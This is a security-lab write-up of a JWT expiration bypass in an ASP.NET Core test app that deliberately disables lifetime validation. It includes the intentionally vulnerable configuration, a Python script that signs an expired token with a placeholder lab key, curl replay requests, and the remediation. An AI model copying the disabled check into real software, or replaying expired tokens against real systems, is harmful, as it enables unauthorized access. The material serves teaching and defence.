# JWT-04 — Token Expiration Bypass

## Overview

This scenario demonstrates a JWT validation vulnerability caused by disabling token lifetime validation.

The application correctly validates the token signature, issuer, and audience, but deliberately ignores the expiration claim (`exp`).

As a result, a cryptographically valid JWT can continue to authenticate a user even after the token has expired.

This scenario demonstrates an important JWT security principle:

> A valid signature proves the authenticity and integrity of a token, but it does not mean that the token is still valid for use.

---

## Vulnerability

JSON Web Tokens commonly contain an `exp` claim that defines the time after which the token must no longer be accepted.

A secure JWT validation process should verify:

- cryptographic signature;
- issuer (`iss`);
- audience (`aud`);
- expiration (`exp`);
- other applicable lifetime constraints.

In this scenario, the vulnerable authentication scheme performs the first three validations but deliberately disables lifetime validation:

```csharp
ValidateLifetime = false
```

Therefore, an expired JWT with an otherwise valid signature remains accepted by the application.

---

## Attack Flow

```text
                    Expired JWT
                        │
                        ▼
                Signature valid?
                        │
                       YES
                        ▼
                  Issuer valid?
                        │
                       YES
                        ▼
                 Audience valid?
                        │
                       YES
                        ▼
                   Token expired
                        │
            ┌───────────┴───────────┐
            │                       │
            ▼                       ▼
      Secure endpoint        Vulnerable endpoint
 ValidateLifetime = true   ValidateLifetime = false
            │                       │
            ▼                       ▼
    401 Unauthorized             200 OK
```

---

## Vulnerable Configuration

The vulnerable authentication scheme is registered separately from the secure JWT configuration.

```csharp
.AddJwtBearer("ExpiredJwt", options =>
{
    options.TokenValidationParameters = new TokenValidationParameters
    {
        ValidateIssuer = true,
        ValidIssuer = jwtSettings.Issuer,

        ValidateAudience = true,
        ValidAudience = jwtSettings.Audience,

        ValidateIssuerSigningKey = true,
        IssuerSigningKey = new SymmetricSecurityKey(
            Encoding.UTF8.GetBytes(jwtSettings.Key)),

        // INTENTIONALLY VULNERABLE
        ValidateLifetime = false,

        ClockSkew = TimeSpan.Zero
    };
});
```

The vulnerability is specifically introduced by:

```csharp
ValidateLifetime = false;
```

Signature, issuer, and audience validation remain enabled.

This distinction is important because JWT-04 is not another signature-validation bypass.

---

## Vulnerable Endpoint

The vulnerable endpoint explicitly uses the `ExpiredJwt` authentication scheme:

```csharp
app.MapGet("/api/vulnerable/expired-token/profile",
        (ClaimsPrincipal user) =>
        {
            return Results.Ok(new
            {
                message = "Expired JWT accepted.",
                warning = "Token lifetime validation is disabled.",
                username = user.Identity?.Name,
                role = user.FindFirst(ClaimTypes.Role)?.Value
            });
        })
    .RequireAuthorization(policy =>
    {
        policy.AuthenticationSchemes.Add("ExpiredJwt");
        policy.RequireAuthenticatedUser();
    });
```

Because the authentication scheme ignores token lifetime, an expired JWT can still create an authenticated identity.

---

# Exploitation

## Step 1 — Create an Expired JWT

For controlled testing, an HS256 JWT was generated using the legitimate signing key configured in the local laboratory.

The token contains the same issuer and audience expected by the application but uses an expiration timestamp in the past.

Example Python script:

```python
import jwt
import time

secret = "LAB_SIGNING_KEY"

now = int(time.time())

payload = {
    "sub": "1",
    "unique_name": "alice",
    "http://schemas.microsoft.com/ws/2008/06/identity/claims/role": "User",

    # Deliberately expired
    "exp": now - 300,

    "iss": "Murayama.JwtSecurityLab",
    "aud": "Murayama.JwtSecurityLab.Client"
}

token = jwt.encode(
    payload,
    secret,
    algorithm="HS256"
)

print(token)
```

The generated token has the following properties:

```text
Signature   → Valid
Issuer      → Valid
Audience    → Valid
Role        → User
Expiration  → Expired
```

The token is therefore cryptographically authentic but no longer temporally valid.

---

## Step 2 — Store the Expired Token

The generated token was stored in an environment variable:

```bash
EXPIRED_TOKEN=$(python3 forge-expired-jwt.py)
```

The value can be inspected with:

```bash
echo "$EXPIRED_TOKEN"
```

---

## Step 3 — Test the Secure Endpoint

The expired token was first submitted to the normal authenticated profile endpoint:

```bash
curl -i http://<LAB_HOST>:5227/api/profile \
  -H "Authorization: Bearer $EXPIRED_TOKEN"
```

The secure authentication scheme performs lifetime validation.

### Result

```text
HTTP/1.1 401 Unauthorized
```

The server also reported that the token had expired:

```text
WWW-Authenticate: Bearer error="invalid_token",
error_description="The token expired..."
```

This demonstrates the expected secure behavior.

The JWT is rejected even though its cryptographic signature is valid.

---

## Step 4 — Test the Vulnerable Endpoint

The exact same expired JWT was then submitted to:

```bash
curl -i http://<LAB_HOST>:5227/api/vulnerable/expired-token/profile \
  -H "Authorization: Bearer $EXPIRED_TOKEN"
```

### Result

```text
HTTP/1.1 200 OK
```

The application returned:

```json
{
  "message": "Expired JWT accepted.",
  "warning": "Token lifetime validation is disabled.",
  "username": "alice",
  "role": "User"
}
```

The expired token successfully created an authenticated identity.

---

# Result Comparison

| Test | Signature | Lifetime | Result |
|---|---|---|---|
| Secure endpoint | Valid | Expired | `401 Unauthorized` |
| Vulnerable endpoint | Valid | Expired | `200 OK` |

The same JWT was used in both requests.

The behavioral difference is caused by the authentication configuration:

```text
/api/profile
        │
        ▼
ValidateLifetime = true
        │
        ▼
Expired token rejected
        │
        ▼
401 Unauthorized
```

versus:

```text
/api/vulnerable/expired-token/profile
        │
        ▼
ValidateLifetime = false
        │
        ▼
Expiration ignored
        │
        ▼
200 OK
```

---

# Why the Attack Works

A JWT can remain cryptographically valid indefinitely as long as its signature remains intact.

Expiration is not enforced by the cryptographic signature itself.

The signature protects claims from unauthorized modification, including the `exp` value, but the application must still evaluate that claim during token validation.

Therefore:

```text
Valid signature
      ≠
Valid session
```

A server that validates the signature but ignores expiration can continue accepting previously issued credentials beyond their intended lifetime.

---

# Security Impact

Accepting expired JWTs increases the useful lifetime of compromised authentication tokens.

Potential consequences include:

- unauthorized access using expired credentials;
- extended account compromise after token theft;
- ineffective access-token expiration;
- increased impact of leaked tokens;
- persistence of authenticated sessions beyond security policy;
- continued access after the expected token lifetime has ended.

The severity depends on the privileges represented by the token and the application's broader session-management controls.

For example, an expired administrative JWT could continue granting privileged access if lifetime validation were disabled.

---

# Root Cause

The root cause is improper JWT validation policy.

The application explicitly disables lifetime validation:

```csharp
ValidateLifetime = false;
```

This causes the authentication middleware to ignore expiration constraints when validating the JWT.

The problem is not:

```text
Broken signature verification
```

but instead:

```text
Incomplete token validation
```

---

# Remediation

JWT lifetime validation should remain enabled:

```csharp
ValidateLifetime = true;
```

A secure configuration should validate all relevant token properties:

```csharp
options.TokenValidationParameters = new TokenValidationParameters
{
    ValidateIssuer = true,
    ValidIssuer = jwtSettings.Issuer,

    ValidateAudience = true,
    ValidAudience = jwtSettings.Audience,

    ValidateIssuerSigningKey = true,
    IssuerSigningKey = new SymmetricSecurityKey(
        Encoding.UTF8.GetBytes(jwtSettings.Key)),

    ValidateLifetime = true,

    ClockSkew = TimeSpan.Zero
};
```

Production applications should additionally define token lifetimes according to their security requirements.

---

# Clock Skew Considerations

JWT validation libraries may allow a small time tolerance to account for clock differences between systems.

ASP.NET Core / Microsoft IdentityModel supports this through:

```csharp
ClockSkew
```

This laboratory uses:

```csharp
ClockSkew = TimeSpan.Zero;
```

to make expiration behavior deterministic during testing.

In production environments, a small clock skew may be appropriate depending on infrastructure and time synchronization requirements.

Clock skew should not be confused with disabling lifetime validation.

A limited tolerance around expiration is fundamentally different from:

```csharp
ValidateLifetime = false;
```

which removes expiration enforcement entirely.

---

# Comparison with Previous Scenarios

| ID | Vulnerability | Attacker Strategy | Token Signature |
|---|---|---|---|
| JWT-01 | Signature Validation Bypass | Modify claims | Invalid |
| JWT-02 | `alg:none` Bypass | Remove signature | Missing |
| JWT-03 | Weak HMAC Secret | Recover secret and forge token | Valid |
| JWT-04 | Token Expiration Bypass | Reuse expired token | Valid |

JWT-04 introduces a different trust failure.

The attacker does not need to modify the token.

Instead:

```text
JWT-01 → Tamper with the token
JWT-02 → Remove the signature
JWT-03 → Forge a valid token
JWT-04 → Reuse an authentic but expired token
```

---

# Security Classification

This scenario is primarily related to improper authentication and session/token lifetime enforcement.

Relevant classifications include:

- **CWE-613 — Insufficient Session Expiration**
- **OWASP API2:2023 — Broken Authentication**
- **OWASP Top 10 A07:2021 — Identification and Authentication Failures**

The exact classification of a real-world finding may depend on how the JWT is used by the affected application.

---

# Evidence

## Secure Endpoint Rejects Expired Token

![Secure endpoint rejects expired JWT](../screenshots/JWT-04/01-secure-endpoint-rejects-expired-token.png)

The normal authentication scheme validates the token lifetime and returns:

```text
401 Unauthorized
```

---

## Vulnerable Endpoint Accepts Expired Token

![Vulnerable endpoint accepts expired JWT](../screenshots/JWT-04/02-vulnerable-endpoint-accepts-expired-token.png)

The vulnerable authentication scheme ignores token expiration and returns:

```text
200 OK
```

using the same expired JWT.

---

# Key Takeaway

JWT security requires validation of more than the cryptographic signature.

A correctly signed JWT can still be invalid because it has expired.

Applications must enforce the complete JWT validation policy:

```text
Signature
   +
Issuer
   +
Audience
   +
Lifetime
   +
Authorization rules
   ↓
Trusted request
```

Ignoring any required validation step can turn an otherwise secure token implementation into an authentication vulnerability.